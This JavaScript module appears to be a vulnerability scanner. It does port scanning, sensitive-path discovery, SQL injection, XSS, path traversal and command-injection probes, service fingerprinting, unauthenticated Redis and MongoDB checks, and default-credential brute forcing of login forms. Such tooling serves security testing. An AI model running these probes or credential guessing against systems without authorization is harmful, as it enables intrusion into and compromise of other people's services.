import net from 'node:net';
import { performance } from 'node:perf_hooks';
import {
  LIMITS, clampInteger, errorText, evidence, mapLimit, resolveHost,
  parseHttpUrl, resolveHttpUrl, request, buildParameterUrl, withTimeout,
} from './scanner-runtime.mjs';

export const COMMON_PORTS = Object.freeze([
  20, 21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 389, 443, 445,
  465, 587, 636, 873, 993, 995, 1080, 1433, 1521, 2375, 3000, 3306,
  3389, 4848, 5432, 5900, 6379, 7001, 8000, 8080, 8081, 8088, 8443,
  8848, 8888, 9000, 9090, 9200, 11211, 27017,
]);

export const DIRECTORY_PATHS = Object.freeze([
  '/admin', '/admin.php', '/administrator', '/wp-admin', '/wp-login.php', '/phpmyadmin',
  '/config.php', '/.env', '/.git/config', '/.git/HEAD', '/backup', '/backup.zip',
  '/backup.tar.gz', '/db.sql', '/dump.sql', '/test.php', '/info.php', '/phpinfo.php',
  '/server-status', '/server-info', '/actuator', '/actuator/env', '/actuator/health',
  '/actuator/info', '/actuator/heapdump', '/actuator/gateway/routes', '/console',
  '/manager/html', '/jmx-console', '/web-console', '/nacos', '/nacos/v1/console/health/readiness',
  '/druid', '/druid/index.html', '/swagger-ui.html', '/swagger-ui/index.html', '/v2/api-docs',
  '/v3/api-docs', '/api-docs', '/.svn/entries', '/.DS_Store', '/web.config', '/crossdomain.xml',
  '/robots.txt', '/sitemap.xml', '/login', '/api', '/api/swagger.json', '/WEB-INF/web.xml',
  '/weblogic', '/wls-wsat/CoordinatorPortType', '/console/login/LoginForm.jsp', '/solr/',
  '/jenkins', '/jenkins/login', '/jenkins/api/json', '/docker/v1.24/info', '/_cat/indices',
  '/_cluster/health', '/_snapshot', '/_utils', '/debug/vars', '/metrics', '/health',
  '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/cgi-bin/', '/axis2/',
]);

const ERROR_PATTERNS = /(?:sql syntax|mysql_fetch|mysqli?_|ora-\d{4}|postgresql.*error|sqlite(?:3)?\.|unclosed quotation mark|quoted string not properly terminated|microsoft ole db provider|odbc sql server driver|sqlstate\[[a-z0-9]+\])/i;
const USERNAMES = ['admin', 'administrator', 'root', 'test', 'user', 'guest', 'manager'];
const PASSWORDS = ['admin', '123456', 'password', '12345678', 'admin123', 'root', '123456789', 'qwerty', '111111', 'P@ssw0rd', 'test123', '123123'];

async function connectPort(address, port, timeout) {
  return new Promise(resolve => {
    const socket = new net.Socket();
    const signal = AbortSignal.timeout(timeout + 250);
    let settled = false;
    const finish = (open, error = null) => {
      if (settled) return;
      settled = true;
      socket.destroy();
      signal.removeEventListener('abort', onAbort);
      resolve(open ? { port, open: true } : { port, open: false, ...(error ? { error } : {}) });
    };
    socket.setTimeout(timeout);
    const onAbort = () => finish(false, '连接超时');
    signal.addEventListener('abort', onAbort, { once: true });
    socket.once('connect', () => finish(true));
    socket.once('timeout', () => finish(false, '连接超时'));
    socket.once('error', error => finish(false, error.code || errorText(error)));
    try {
      socket.connect({ host: address, port, family: net.isIP(address) });
    } catch (error) {
      finish(false, errorText(error));
    }
  });
}

export async function scanPorts(host, ports = null) {
  const selected = ports == null ? [...COMMON_PORTS] : [...new Set((Array.isArray(ports) ? ports : String(ports).split(','))
    .map(Number).filter(port => Number.isInteger(port) && port >= 1 && port <= 65535))].slice(0, 1024);
  if (!selected.length) throw new Error('没有有效端口');
  const target = await resolveHost(host);
  const timeout = 2000;
  const results = await mapLimit(selected, 24, port => withTimeout(
    () => connectPort(target.address, port, timeout),
    timeout + 500,
    '端口连接超时',
  ).catch(() => ({ port, open: false })));
  return results.filter(result => result.open).map(({ port, open }) => ({ port, open }));
}

export async function scanDirs(baseUrl) {
  let { url: base } = await resolveHttpUrl(baseUrl);
  
  try {
    const root = await request(base, { method: 'HEAD', readBody: false, timeout: 3000 });
    const location = root.headers.location || '';
    if (root.status >= 300 && root.status < 400 && location) {
      const next = new URL(location, base);
      if (isSchemeUpgrade(base, next)) base = next;
    }
  } catch {}
  return (await mapLimit(DIRECTORY_PATHS, LIMITS.concurrency, async pathname => {
    const url = new URL(pathname, base);
    let response;
    let method = 'HEAD';
    try {
      response = await request(url, { method, readBody: false, timeout: 3000 });
      if (response.status === 405 || response.status === 501) {
        method = 'GET';
        response = await request(url, { method, timeout: 3000, maxBytes: 16384 });
      }
      if (response.status >= 400) return null;
      return { path: pathname, status: response.status, url: url.href, method };
    } catch {
      return null;
    }
  })).filter(Boolean);
}

async function baseline(url) {
  return request(url, { timeout: 5000, maxBytes: 256 * 1024 });
}

function isSchemeUpgrade(from, to) {
  return from.protocol === 'http:' && to.protocol === 'https:' && from.host === to.host
    && from.pathname === to.pathname && from.search === to.search;
}



async function baselineWithUpgrade(input) {
  let current;
  try { current = parseHttpUrl(input); } catch { return { input, base: await baseline(input) }; }
  let base = await baseline(current.href);
  for (let hop = 0; hop < 2; hop++) {
    const location = base.headers.location || '';
    if (base.status < 300 || base.status >= 400 || !location) break;
    let next;
    try { next = new URL(location, current); } catch { break; }
    if (!isSchemeUpgrade(current, next)) break;
    current = next;
    base = await baseline(current.href);
  }
  return { input: current.href, base };
}

export async function scanSQLi(input) {
  const resolved = await baselineWithUpgrade(input);
  input = resolved.input;
  const base = resolved.base;
  const cases = [
    { type: 'boolean-true', payload: "' AND '1'='1" },
    { type: 'boolean-false', payload: "' AND '1'='2" },
    { type: 'error-based', payload: "'" },
    { type: 'time-based', payload: "' AND SLEEP(5)-- -" },
  ];
  const responses = await mapLimit(cases, 2, async test => {
    const { url, parameter } = buildParameterUrl(input, test.payload);
    try {
      const response = await request(url, { timeout: test.type === 'time-based' ? 10000 : 5000, maxBytes: 256 * 1024 });
      return { ...test, response, parameter, testUrl: url.href };
    } catch (error) {
      return { ...test, error: errorText(error), parameter, testUrl: url.href };
    }
  });
  const results = [];
  const byType = Object.fromEntries(responses.map(item => [item.type, item]));
  for (const test of responses) {
    if (!test.response) continue;
    const { response } = test;
    if (test.type === 'error-based' && ERROR_PATTERNS.test(response.body) && !ERROR_PATTERNS.test(base.body)) {
      results.push({ type: test.type, payload: test.payload, parameter: test.parameter, url: test.testUrl, evidence: evidence(response.body.match(ERROR_PATTERNS)?.[0] || response.body) });
    }
    if (test.type === 'time-based' && response.elapsed >= 4500 && response.elapsed >= base.elapsed + 3500) {
      results.push({ type: test.type, payload: test.payload, parameter: test.parameter, url: test.testUrl, evidence: `基线 ${base.elapsed}ms，探测 ${response.elapsed}ms` });
    }
  }
  const truth = byType['boolean-true'];
  const falsity = byType['boolean-false'];
  if (truth?.response && falsity?.response && !truth.error && !falsity.error) {
    const lengthDelta = Math.abs(truth.response.body.length - falsity.response.body.length);
    const statusChanged = truth.response.status !== falsity.response.status;
    if ((lengthDelta >= 20 || statusChanged) && truth.response.status === base.status) {
      results.push({
        type: 'boolean-based', payload: `${truth.payload} / ${falsity.payload}`, parameter: truth.parameter,
        url: truth.testUrl, evidence: `真/假响应状态 ${truth.response.status}/${falsity.response.status}，长度 ${truth.response.body.length}/${falsity.response.body.length}`,
      });
    }
  }
  return results;
}

export async function scanXSS(input) {
  const upgraded = await baselineWithUpgrade(input).catch(() => null);
  if (upgraded) input = upgraded.input;
  const marker = `sa${Date.now().toString(36)}`;
  const payload = `<script>alert('${marker}')</script>`;
  const { url, parameter } = buildParameterUrl(input, payload);
  try {
    const response = await request(url, { timeout: 5000, maxBytes: 512 * 1024 });
    if (response.body.includes(payload)) return [{ type: 'reflected-xss', payload, parameter, url: url.href, evidence: `Payload 原样返回：${marker}` }];
  } catch {}
  return [];
}

export async function scanLFI(input) {
  const tests = [
    { payload: '../../../../etc/passwd', pattern: /root:.*:0:0:/, platform: 'linux' },
    { payload: '..\\..\\..\\..\\windows\\win.ini', pattern: /\[fonts\]|\[extensions\]/i, platform: 'windows' },
    { payload: '....//....//....//etc/passwd', pattern: /root:.*:0:0:/, platform: 'linux-filter-bypass' },
  ];
  let base;
  try { ({ input, base } = await baselineWithUpgrade(input)); } catch { return []; }
  return (await mapLimit(tests, 2, async test => {
    const { url, parameter } = buildParameterUrl(input, test.payload);
    try {
      const response = await request(url, { timeout: 5000, maxBytes: 256 * 1024 });
      if (test.pattern.test(response.body) && !test.pattern.test(base.body)) {
        return { type: 'lfi-path-traversal', payload: test.payload, parameter, url: url.href, platform: test.platform, evidence: evidence(response.body.match(test.pattern)?.[0]) };
      }
    } catch {}
    return null;
  })).filter(Boolean);
}

export async function scanCommandInjection(input) {
  const marker = `sa${Date.now().toString(36)}`;
  const tests = [
    { payload: `;echo ${marker}`, shell: 'unix' },
    { payload: `|echo ${marker}`, shell: 'unix' },
    { payload: `&echo ${marker}`, shell: 'windows' },
  ];
  let base;
  try { ({ input, base } = await baselineWithUpgrade(input)); } catch { return []; }
  return (await mapLimit(tests, 2, async test => {
    const { url, parameter } = buildParameterUrl(input, test.payload);
    try {
      const response = await request(url, { timeout: 5000, maxBytes: 256 * 1024 });
      if (response.body.includes(marker) && !base.body.includes(marker)) {
        return { type: 'command-injection', payload: test.payload, parameter, url: url.href, shell: test.shell, evidence: `回显随机标记 ${marker}` };
      }
    } catch {}
    return null;
  })).filter(Boolean);
}

export async function scanOpenRedirect(input) {
  try { ({ input } = await baselineWithUpgrade(input)); } catch {}
  const destination = 'https://example.com/prompt-suite-redirect-check';
  const payloads = [destination, '//example.com/prompt-suite-redirect-check'];
  return (await mapLimit(payloads, 2, async payload => {
    const { url, parameter } = buildParameterUrl(input, payload);
    url.searchParams.set(parameter, payload);
    try {
      const response = await request(url, { timeout: 5000, readBody: false, redirect: 'manual' });
      const location = response.headers.location || '';
      if (response.status >= 300 && response.status < 400 && /^https?:\/\/example\.com\/|^\/\/example\.com\//i.test(location)) {
        return { type: 'open-redirect', payload, parameter, url: url.href, status: response.status, location, evidence: `Location: ${location}` };
      }
    } catch {}
    return null;
  })).filter(Boolean);
}

function addFinding(results, component, evidenceText, url, extra = {}) {
  if (!results.some(item => item.component === component && item.evidence === evidenceText)) {
    results.push({ component, evidence: evidenceText, url, ...extra });
  }
}

async function probeHttp(url, method = 'GET') {
  const response = await request(url, { method, timeout: 4000, maxBytes: 128 * 1024 });
  return response;
}

async function fingerprintHttp(base, results) {
  let main;
  try { main = await probeHttp(base); } catch (error) { results.push({ component: 'HTTP', evidence: errorText(error), url: base.href, error: true }); return; }
  const headers = main.headers;
  const body = main.body;
  const server = headers.server || '';
  if (server) addFinding(results, 'Web Server', server, base.href);
  if (/weblogic|wls/i.test(server) || /weblogic/i.test(body)) addFinding(results, 'Weblogic', server || '页面 WebLogic 标识', base.href);
  if (/shiro/i.test(body)) addFinding(results, 'Apache Shiro', '页面 Shiro 标识', base.href);
  if (/whitelabel error|x-application-context/i.test(body) || headers['x-application-context']) addFinding(results, 'Spring Boot', 'Whitelabel / x-application-context', base.href);
  if (/thinkphp/i.test(body) || /thinkphp/i.test(headers['x-powered-by'] || '')) addFinding(results, 'ThinkPHP', 'ThinkPHP 标识', base.href);
  if (/nacos/i.test(body) || base.port === '8848') addFinding(results, 'Nacos', body.match(/.{0,30}nacos.{0,50}/i)?.[0] || '8848 服务端口', base.href);
  if (/jenkins/i.test(body) || headers['x-jenkins']) addFinding(results, 'Jenkins', headers['x-jenkins'] ? `X-Jenkins: ${headers['x-jenkins']}` : 'Jenkins 页面标识', base.href);
  if (/elasticsearch/i.test(body) || /"tagline"\s*:\s*"You Know, for Search"/i.test(body)) addFinding(results, 'Elasticsearch', '集群 JSON 标识', base.href);
  if (/docker/i.test(server) || /"ApiVersion"\s*:/.test(body)) addFinding(results, 'Docker API', server || 'Docker API 响应', base.href);

  const shiro = await request(base, { headers: { cookie: 'rememberMe=promptSuiteProbe' }, timeout: 4000, maxBytes: 16384 }).catch(() => null);
  if (shiro?.headers['set-cookie']?.includes('rememberMe=deleteMe')) addFinding(results, 'Apache Shiro', 'rememberMe=deleteMe 响应 Cookie', base.href);

  const checks = [
    { path: '/actuator', component: 'Spring Actuator', pattern: /"_links"|"status"/i, unauthorized: true },
    { path: '/actuator/env', component: 'Spring Actuator', pattern: /"propertySources"|"activeProfiles"/i, unauthorized: true },
    { path: '/nacos/v1/console/health/readiness', component: 'Nacos', pattern: /ok|nacos/i, unauthorized: true },
    { path: '/nacos/v1/auth/users?pageNo=1&pageSize=1', component: 'Nacos', pattern: /"username"|"totalCount"/i, unauthorized: true },
    { path: '/console/login/LoginForm.jsp', component: 'Weblogic Console', pattern: /weblogic|login/i, unauthorized: false },
    { path: '/wls-wsat/CoordinatorPortType', component: 'Weblogic WSAT', pattern: /CoordinatorPortType|wls-wsat|xml/i, unauthorized: false },
    { path: '/index.php', component: 'ThinkPHP', pattern: /thinkphp/i, unauthorized: false },
    { path: '/api/json', component: 'Jenkins', pattern: /"jobs"|"nodeDescription"/i, unauthorized: true },
    { path: '/jenkins/api/json', component: 'Jenkins', pattern: /"jobs"|"nodeDescription"/i, unauthorized: true },
    { path: '/_cluster/health', component: 'Elasticsearch', pattern: /"cluster_name"|"status"/i, unauthorized: true },
    { path: '/_cat/indices', component: 'Elasticsearch', pattern: /\S+\s+\S+\s+\S+/, unauthorized: true },
    { path: '/v1.24/info', component: 'Docker API', pattern: /"ServerVersion"|"Containers"|"ApiVersion"/i, unauthorized: true },
  ];
  await mapLimit(checks, 4, async check => {
    const url = new URL(check.path, base);
    const response = await request(url, { timeout: 3500, maxBytes: 65536 }).catch(() => null);
    if (response && response.status >= 200 && response.status < 300 && check.pattern.test(response.body)) {
      addFinding(results, check.component, evidence(response.body), url.href, check.unauthorized ? { unauthorized: true } : {});
    }
  });
}

async function fingerprintTcp(host, results) {
  const services = [
    { port: 6379, component: 'Redis', payload: '*1\r\n$4\r\nPING\r\n', pattern: /\+PONG|\-NOAUTH|\-ERR/ },
    { port: 27017, component: 'MongoDB', payload: null, pattern: null },
  ];
  const checks = await mapLimit(services, 2, async service => {
    const connection = await withTimeout(() => connectWithBanner(host, service.port, service.payload, 2000), 2500, 'TCP 探测超时').catch(() => ({ open: false, banner: '', binary: Buffer.alloc(0) }));
    if (!connection.open) return null;
    if (service.component === 'Redis') {
      if (/\+PONG/.test(connection.banner)) return { component: 'Redis', evidence: 'PING 返回 PONG，无需认证', port: service.port, unauthorized: true };
      if (/NOAUTH|Authentication required/i.test(connection.banner)) return { component: 'Redis', evidence: evidence(connection.banner), port: service.port };
    }
    if (service.component === 'MongoDB') {
      const hello = Buffer.alloc(47);
      hello.writeInt32LE(47, 0); hello.writeInt32LE(1, 4); hello.writeInt32LE(0, 8); hello.writeInt32LE(2013, 12);
      hello.writeInt32LE(0, 16); hello.writeInt32LE(1, 20); hello.writeInt32LE(0, 24); hello.writeInt16LE(1, 28);
      hello.writeUInt8(0, 30); hello.writeInt32LE(16, 31); hello.writeUInt8(16, 35); hello.write(Buffer.from('ismaster\0', 'ascii'), 36); hello.writeInt32LE(1, 45);
      const response = await withTimeout(() => connectWithBanner(host, service.port, hello, 2000, true, true), 2500, 'MongoDB 握手超时').catch(() => ({ open: false, banner: '', binary: Buffer.alloc(0) }));
      if (response.open && response.binary.length >= 16) {
        const messageLength = response.binary.readInt32LE(0);
        const responseTo = response.binary.readInt32LE(8);
        if (messageLength >= 16 && responseTo === 1) {
          const query = Buffer.alloc(66);
          query.writeInt32LE(66, 0); query.writeInt32LE(2, 4); query.writeInt32LE(0, 8); query.writeInt32LE(2013, 12);
          query.writeInt32LE(0, 16); query.write(Buffer.from('admin.$cmd\0', 'ascii'), 20);
          query.writeInt32LE(0, 31); query.writeInt32LE(-1, 35); query.writeInt32LE(27, 39);
          query.writeUInt8(16, 43); query.writeInt32LE(14, 44); query.write(Buffer.from('listDatabases\0', 'ascii'), 48); query.writeInt32LE(1, 62);
          const listing = await withTimeout(() => connectWithBanner(host, service.port, query, 2000, true, true), 2500, 'MongoDB 只读查询超时').catch(() => ({ open: false, binary: Buffer.alloc(0) }));
          const ok = listing.binary.length >= 52 && listing.binary.readInt32LE(8) === 2 ? listing.binary.readDoubleLE(44) : 0;
          return { component: 'MongoDB', evidence: ok === 1 ? 'listDatabases 只读查询成功，无需认证' : 'ismaster 握手成功', port: service.port, ...(ok === 1 ? { unauthorized: true } : {}) };
        }      }
      return { component: 'MongoDB', evidence: '27017 TCP 开放', port: service.port };
    }
    return null;
  });
  for (const check of checks) if (check) addFinding(results, check.component, check.evidence, `tcp://${host}:${check.port}`, { port: check.port, ...(check.unauthorized ? { unauthorized: true } : {}) });
}

async function connectWithBanner(host, port, payload, timeout, binary = false, connected = false) {
  return new Promise(resolve => {
    const socket = new net.Socket();
    const signal = AbortSignal.timeout(timeout + 250);
    let data = Buffer.alloc(0);
    let done = false;
    const finish = open => {
      if (done) return;
      done = true;
      socket.destroy();
      signal.removeEventListener('abort', onAbort);
      resolve({ open, banner: data.toString('utf8', 0, Math.min(data.length, 2048)), binary: data });
    };
    socket.setTimeout(timeout);
    const onAbort = () => finish(false);
    signal.addEventListener('abort', onAbort, { once: true });
    socket.on('data', chunk => {
      data = Buffer.concat([data, chunk]).subarray(0, 65536);
      if (!binary || (data.length >= 16 && data.length >= data.readInt32LE(0))) finish(true);
    });
    socket.on('connect', () => {
      if (!payload) finish(true);
      else socket.write(payload);
    });
    socket.on('timeout', () => finish(connected || data.length > 0));
    socket.on('error', () => finish(false));
    socket.on('end', () => finish(connected || data.length > 0));
    try { socket.connect(port, host); } catch { finish(false); }
  });
}

export async function fingerprint(input, options = {}) {
  const results = [];
  const text = String(input ?? '').trim();
  if (!text) throw new Error('目标不能为空');
  if (/^[a-z]+:\/\//i.test(text) && !/^https?:\/\//i.test(text)) throw new Error('仅支持 HTTP/HTTPS URL 或主机名');
  if (text.includes('://') || text.includes('/') || text.includes('?') || text.includes('#') || /^\[[^\]]+\]:\d+$/.test(text) || /^[^:\s]+:\d+$/.test(text)) {
    const { url, target } = await resolveHttpUrl(text);
    await fingerprintHttp(url, results);
    if (!options.skipTcp) await fingerprintTcp(target.address, results);
  } else {
    const target = await resolveHost(text);
    const hostHeader = text.includes(':') ? `[${text}]` : text;
    const url = new URL(`http://${hostHeader}/`);
    await fingerprintHttp(url, results);
    if (!options.skipTcp) await fingerprintTcp(target.address, results);
  }
  return results;
}

function decodeHtml(value) {
  return String(value || '').replace(/&amp;/gi, '&').replace(/&quot;/gi, '"').replace(/&#39;|&apos;/gi, "'").replace(/&lt;/gi, '<').replace(/&gt;/gi, '>');
}

function tagAttributes(source) {
  const attrs = {};
  const text = String(source || '');
  const pattern = /([^\s=/>]+)(?:\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+)))?/g;
  let match;
  while ((match = pattern.exec(text))) {
    attrs[match[1].toLowerCase()] = decodeHtml(match[2] ?? match[3] ?? match[4] ?? '');
  }
  return attrs;
}



export function discoverLoginForms(pageUrl, html) {
  const forms = [];
  const formPattern = /<form\b([^>]*)>([\s\S]*?)<\/form\s*>/gi;
  let match;
  while ((match = formPattern.exec(String(html || '')))) {
    const attrs = tagAttributes(match[1]);
    const method = String(attrs.method || 'get').toLowerCase();
    if (method !== 'post') continue;
    let actionUrl;
    try {
      actionUrl = new URL(attrs.action || pageUrl.href, pageUrl);
    } catch {
      continue;
    }
    if (!['http:', 'https:'].includes(actionUrl.protocol) || actionUrl.host !== pageUrl.host) continue;
    if (pageUrl.protocol === 'https:' && actionUrl.protocol !== 'https:') continue;
    const inputs = [];
    const inputPattern = /<input\b([^>]*)>/gi;
    let input;
    while ((input = inputPattern.exec(match[2]))) {
      const item = tagAttributes(input[1]);
      if (!item.name) continue;
      inputs.push({ name: item.name, type: String(item.type || 'text').toLowerCase(), value: item.value || '' });
    }
    const pass = inputs.find(item => item.type === 'password');
    if (!pass) continue;
    const user = inputs.find(item => ['text', 'email', 'tel'].includes(item.type)
      && /(?:user|login|account|email|uname|uid|j_username)/i.test(item.name))
      || inputs.find(item => item.type === 'email')
      || inputs.find(item => item.type === 'text');
    if (!user) continue;
    forms.push({
      action: actionUrl.href,
      host: actionUrl.host,
      userField: user.name,
      passField: pass.name,
      hidden: inputs.filter(item => item.type === 'hidden' && item.name !== user.name && item.name !== pass.name).map(item => [item.name, item.value]),
    });
  }
  return forms;
}

async function fetchLoginPage(start, timeout) {
  let current = new URL(start.href);
  for (let hop = 0; hop < 4; hop++) {
    const response = await request(current, { timeout, maxBytes: 512 * 1024 });
    const location = response.headers.location || '';
    if (![301, 302, 303, 307, 308].includes(response.status) || !location) return { url: current, response };
    let next;
    try { next = new URL(location, current); } catch { return { url: current, response }; }
    
    if (!['http:', 'https:'].includes(next.protocol) || next.host !== current.host) return { url: current, response };
    if (current.protocol === 'https:' && next.protocol !== 'https:') return { url: current, response };
    current = next;
  }
  return { url: current, response: { status: 0, headers: {}, body: '', elapsed: 0 } };
}

async function loginRequest(form, username, password) {
  const fields = new URLSearchParams();
  for (const [name, value] of form.hidden || []) fields.append(name, value);
  fields.set(form.userField, username);
  fields.set(form.passField, password);
  try {
    const origin = new URL(form.action).origin;
    const response = await request(form.action, {
      method: 'POST',
      headers: { 'content-type': 'application/x-www-form-urlencoded', origin, referer: form.action },
      body: fields.toString(),
      timeout: 4000,
      maxBytes: 65536,
      readBody: true,
    });
    const location = response.headers.location || '';
    const body = response.body;
    if (response.status === 429 || response.status >= 500) {
      return { success: false, status: response.status, url: form.action, error: `HTTP ${response.status}` };
    }
    const failure = /(?:incorrect|invalid|failed|错误|失败|密码错误|用户名或密码|login(?:error| failed)|unauthorized)/i.test(body + location);
    const successMarker = /(?:logout|log out|dashboard|welcome|退出登录|注销|用户中心)/i.test(body);
    
    
    let redirectSuccess = false;
    if ([302, 303].includes(response.status) && location) {
      try {
        const from = parseHttpUrl(form.action);
        const to = new URL(location, from);
        const schemeOnly = isSchemeUpgrade(from, to);
        const rootToRoot = from.pathname === '/' && to.pathname === '/';
        const loginLike = /login|signin|error|denied|forbidden/i.test(to.pathname + to.search);
        redirectSuccess = !schemeOnly && !rootToRoot && !loginLike && to.host === from.host;
      } catch { redirectSuccess = false; }
    }
    if ((response.status >= 200 && response.status < 300 && successMarker && !failure) || redirectSuccess) {
      return { username, password, success: true, status: response.status, url: form.action, evidence: evidence(redirectSuccess ? location : body) };
    }
    if (response.status >= 300 && response.status < 400 && location && !redirectSuccess) {
      return { success: false, status: response.status, url: form.action, evidence: `HTTP ${response.status} 跳转 ${evidence(location, 160)}，未确认登录成功` };
    }
    return { success: false, status: response.status, url: form.action, evidence: failure ? '响应包含登录失败特征' : '未确认登录成功，保留人工复核' };
  } catch (error) {
    return { success: false, url: form.action, error: errorText(error) };
  }
}

export async function weakLogin(input, options = {}) {
  const { url } = await resolveHttpUrl(input);
  const delay = clampInteger(options.delay ?? options.delayMs, 0, 60000, 500);
  const timeout = clampInteger(options.timeout, 1000, 300000, 120000);
  const deadline = Date.now() + timeout;
  let page;
  try {
    page = await fetchLoginPage(url, Math.min(timeout, 7000));
  } catch (error) {
    return { target: url.href, results: [], attempted: 0, successCount: 0, failed: 0, errors: [{ error: errorText(error) }], skipped: true, reason: `登录页面读取失败：${errorText(error)}` };
  }
  const forms = discoverLoginForms(page.url, page.response.body);
  if (!forms.length) {
    return {
      target: page.url.href,
      results: [],
      attempted: 0,
      successCount: 0,
      failed: 0,
      errors: [],
      skipped: true,
      reason: '目标页面未发现可识别的同站 POST 用户名/密码登录表单；未发起口令尝试。请填写具体登录页 URL。',
    };
  }
  const form = forms[0];
  const results = [];
  const errors = [];
  let attempted = 0;
  let failed = 0;
  const pairs = USERNAMES.flatMap(username => PASSWORDS.map(password => ({ username, password })));
  for (let index = 0; index < pairs.length; index++) {
    if (Date.now() >= deadline) {
      errors.push({ error: '达到弱口令扫描总时限', remaining: pairs.length - index });
      break;
    }
    const pair = pairs[index];
    const result = await loginRequest(form, pair.username, pair.password);
    attempted += 1;
    if (result.success) results.push(result);
    else if (result.error) errors.push({ username: pair.username, error: result.error });
    else failed += 1;
    if (result.success && options.stopOnSuccess !== false) break;
    if (index + 1 < pairs.length && delay > 0) {
      await new Promise(resolve => setTimeout(resolve, Math.min(delay, Math.max(0, deadline - Date.now()))));
    }
  }
  return {
    target: page.url.href,
    form: { action: form.action, method: 'POST', userField: form.userField, passField: form.passField },
    results,
    attempted,
    successCount: results.length,
    failed,
    errors,
    skipped: false,
    partial: errors.length > 0,
  };
}

export async function oneClick(target) {
  const started = Date.now();
  const report = { target, startedAt: new Date(started).toISOString(), tasks: {}, errors: [] };
  const text = String(target ?? '').trim();
  if (!text) throw new Error('目标不能为空');
  const host = text.includes('://') ? parseHttpUrl(text).hostname : text;
  const base = text.includes('://') ? text : `http://${text}`;
  const parsedBase = parseHttpUrl(base);
  const isWeb = text.includes('://') || text.includes('/') || net.isIP(parsedBase.hostname) === 0;
  const jobs = [
    ['ports', () => scanPorts(host)],
    ['fingerprint', () => fingerprint(text, { skipTcp: true })],
  ];
  if (isWeb) {
    jobs.push(['dirs', () => scanDirs(base)]);
    if (parsedBase.search) {
      jobs.push(['sqli', () => scanSQLi(base)]);
      jobs.push(['xss', () => scanXSS(base)]);
      jobs.push(['lfi', () => scanLFI(base)]);
      jobs.push(['commandInjection', () => scanCommandInjection(base)]);
      jobs.push(['openRedirect', () => scanOpenRedirect(base)]);
    }
  }
  const completed = await mapLimit(jobs, 3, async ([name, task]) => {
    const taskStarted = performance.now();
    try {
      return { name, results: await task(), elapsed: Math.round(performance.now() - taskStarted) };
    } catch (error) {
      return { name, error: errorText(error), results: [], elapsed: Math.round(performance.now() - taskStarted) };
    }
  });
  for (const item of completed) {
    report.tasks[item.name] = { results: item.results, elapsed: item.elapsed, ...(item.error ? { error: item.error } : {}) };
    if (item.error) report.errors.push({ task: item.name, error: item.error });
    report[item.name] = item.results;
  }
  report.elapsed = Date.now() - started;
  report.finishedAt = new Date().toISOString();
  return report;
}
